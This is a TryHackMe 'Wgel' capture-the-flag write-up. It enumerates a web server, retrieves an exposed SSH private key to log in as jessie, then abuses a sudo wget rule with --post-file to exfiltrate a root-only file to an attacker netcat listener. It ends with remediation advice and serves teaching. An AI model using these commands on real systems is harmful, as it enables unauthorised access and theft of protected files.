# Wgel CTF

- *Platform:* TryHackMe
- *Category:* Web Enumeration / Linux Privilege Escalation
- *Difficulty:* Easy
- *Topics:* HTML Source Comments, Gobuster Directory Enumeration, Exposed .ssh/id_rsa, SSH Key Authentication, Sudo Misconfiguration, GTFOBins (wget), Data Exfiltration with Netcat

---

## 🎯 Objective
Enumerate the web server, find hidden directories and leaked credentials/keys via information disclosure, gain SSH access as jessie, and escalate privileges to root using a misconfigured sudo rule.

---

## 🔍 1. Enumeration

### Nmap Scan
bash
nmap -Pn -sV -p 22,80 <TARGET_IP>


*Open Ports:*
- 22/tcp — OpenSSH (SSH)
- 80/tcp — Apache httpd (Ubuntu Default Page)

### Web Source Inspection
Viewing the page source (Ctrl + U) on http://<TARGET_IP>/ revealed a developer comment:
html
<!-- Jessie don't forget to udate the website -->

*Clue:* Valid username jessie.

### Directory Brute-Forcing (gobuster)
bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt


*Key Result:*
- /sitemap/ — Status: 301 (Moved Permanently) (directory exists)

*Understanding Gobuster Status Codes:*
- 200 OK: File/page accessible
- 301 Moved: Directory exists (redirects to /dir/)
- 403 Forbidden: Exists, but direct listing/access blocked (e.g., .htaccess, .htpasswd)
- 404 Not Found: Does not exist

---

## 💥 2. Exploitation Chain

### Step 1: Exposed SSH Private Key
Inside the web-accessible /sitemap/ directory, a hidden .ssh folder was exposed containing an unprotected private key (id_rsa).

Download the key to Kali:
bash
wget http://<TARGET_IP>/sitemap/.ssh/id_rsa
# or
curl -O http://<TARGET_IP>/sitemap/.ssh/id_rsa

(Note: curl -O saves the response to a local file; curl without -O only prints it to the terminal.)

### Step 2: Fix Key Permissions & SSH Login
OpenSSH rejects private keys readable by other users:
bash
chmod 600 id_rsa
ssh -i id_rsa jessie@<TARGET_IP>


*Result:* Shell access as jessie@CorpOne.

---

## 👑 3. Privilege Escalation

### Step 1: Local Enumeration
bash
ls -la
cat Documents/user_flag.txt
sudo -l


*Observations:*
- .bash_history is symlinked to /dev/null (empty; cannot read command history).
- sudo -l revealed:
text
(root) NOPASSWD: /usr/bin/wget


### Step 2: Exploit sudo wget via GTFOBins
Because wget runs as root, --post-file can read root-only files and send them in an HTTP POST request body.

1. Start a Netcat listener on Kali (Tab 1):
bash
nc -lvnp 8000


2. Exfiltrate /root/root_flag.txt from the target (Tab 2):
bash
sudo wget --post-file=/root/root_flag.txt http://<KALI_IP>:8000

(Important: use the absolute path /root/root_flag.txt, not root/root_flag.txt.)

3. Check the Netcat listener: the raw HTTP POST request contains the root flag in the body.

---

## 🚩 4. Flags
- *User Flag (Documents/user_flag.txt):* <REDACTED>
- *Root Flag (/root/root_flag.txt):* <REDACTED>

---

## 🛡️ 5. Remediation
- Remove HTML comments and sensitive notes from public web pages.
- Never store .ssh private keys or backups inside web-accessible directories.
- Enforce passphrases on SSH keys and disable direct web access to dot-directories.
- Remove NOPASSWD sudo permissions on general-purpose tools like wget, curl, tar, zip, or vim.
- Restrict outbound network traffic from servers to prevent easy data exfiltration.

---

## 🧠 6. Key Takeaways / New Concepts
- *HTML comments (<!-- -->)* in page source often leak usernames or internal notes.
- *Gobuster* brute-forces hidden paths using a wordlist and classifies them via HTTP status codes (200, 301, 403).
- *.ssh/id_rsa* is an SSH private key; if exposed, it allows login without a password.
- *curl -O / wget* downloads remote files locally; *chmod 600* is required before using a key with SSH.
- *GTFOBins (sudo wget)*: --post-file turns root-owned wget into an arbitrary root-file reader/exfiltrator.
- *Netcat (nc -lvnp 8000)* can act as a lightweight listener to capture raw HTTP POST requests.
